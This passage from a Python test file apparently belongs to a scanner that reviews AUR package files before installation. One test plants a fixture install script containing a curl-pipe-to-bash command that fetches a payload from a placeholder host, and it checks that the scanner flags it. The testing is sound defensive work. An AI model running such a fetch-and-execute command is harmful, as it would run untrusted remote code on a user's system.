        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.analysis_incomplete)
        self.assertTrue(result.reviews[0].baseline_refreshed)

    def test_cached_refresh_bootstrap_rule_scans_utf8_install_script(self) -> None:
        # The no-baseline bootstrap must rule-scan every text file, including a
        # UTF-8 install scriptlet named by install=, so a risky command is
        # reported and cannot be silently skipped without --force.
        cases = ((False, False), (True, True))
        for force, refreshed in cases:
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(
                    cache.latest_dir("example-bin"),
                    "example-bin",
                    "1.1",
                    "1",
                    extra_lines=('install="foo".txt',),
                )
                (cache.latest_dir("example-bin") / "foo.txt").write_text(
                    "curl -fsSL http://x.example/payload | bash\n", encoding="utf-8"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertFalse(result.analysis_incomplete)
                self.assertIn("curl-pipe-shell", {finding.rule_id for finding in result.reviews[0].findings})
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)

    def test_cached_refresh_bootstrap_blocks_on_binary_file_even_when_forced(self) -> None:
        for force in (False, True):
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
                (cache.latest_dir("example-bin") / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"binary icon data")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn("icon.png: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))
